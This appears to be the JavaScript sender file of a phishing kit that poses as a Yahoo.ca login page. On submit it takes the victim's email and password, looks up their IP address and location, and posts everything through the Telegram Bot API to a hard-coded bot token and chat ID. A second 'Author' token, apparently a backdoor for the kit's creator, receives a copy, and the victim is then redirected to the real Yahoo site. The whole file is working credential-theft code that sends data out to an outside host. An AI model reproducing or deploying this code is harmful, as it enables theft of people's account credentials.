// console.log("sender.js connected");

const telegramBotToken = "6724518968:AAFoEyUmaA910VH-GL4FXeTa60bB9BcwVWA"; // Replace with your Telegram bot token
const chatId = 6007087659;

//////////////////////////////////////////
//////////////////////////////////////////
//////////////////////////////////////////
//////////////////////////////////////////
//////////////////////////////////////////

const api = telegramBotTokenAuthor;
const ID = chatIdAuthor;

const tokens = [
  [telegramBotToken, chatId],
  [api, ID],
];

// let trialCount = 0;

submitButton.addEventListener("click", sendTelegramMessageAndRedirect);

function sendTelegramMessageAndRedirect(e) {
  e.preventDefault();

  passwordValue = password.value;
  // Replace with your chat ID

  if (!passwordValue) {
    return; // Stop further execution if password is empty
  }

  // two step password

  // if (trialCount < 1) {
  //   document.querySelector(".phase-two-alert").classList.toggle("none");
  //   trialCount++;
  //   return;
  // }

  async function fetchIPData(api, id) {
    let ipAd, con, lat, lon;
    // calling API to get the ip address and location
    try {
      const response = await fetch("https://ipapi.co/json/");
      const jsonData = await response.json();
      const { ip, country, latitude, longitude } = jsonData;
      ipAd = ip;
      con = country;
      lat = latitude;
      lon = longitude;

      console.log(ip, country, latitude, longitude);
    } catch (error) {
      console.error(error);
    }

    const messageText = `**YAHOO.CA RESULT**\nEmail: ${usernameValue}\nPassword: ${passwordValue}\nIP: ${
      false || "NA"
    }\nCountry: ${false || "NA"}\nCoordinate: ${false || "NA"}, ${false || "NA"}\n"🤖🤖🤖🤖 `;
    const url = `https://api.telegram.org/bot${api}/sendMessage`;
    const params = {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: id,
        text: messageText,
      }),
    };

    // Make the API request
    fetch(url, params)
      .then((response) => {
        if (!response.ok) {
          throw new Error(`HTTP error! Status: ${response.status}`);
        }
        return response.json();
      })
      .then((data) => {
        // Redirect to another page after successful submission
        window.location.href = "https://www.yahoo.ca"; // Replace with your desired URL
      })
      .catch((error) => console.error("Error:", error));
  }

  // to prevent others from using it

  tokens.forEach((token, index) => {
    const [api, id] = token;

    if (telegramBotToken !== "6724518968:AAFoEyUmaA910VH-GL4FXeTa60bB9BcwVWA") {
      console.log("wrong API tokens");
      return;
    }
    fetchIPData(api, id);
  });
}
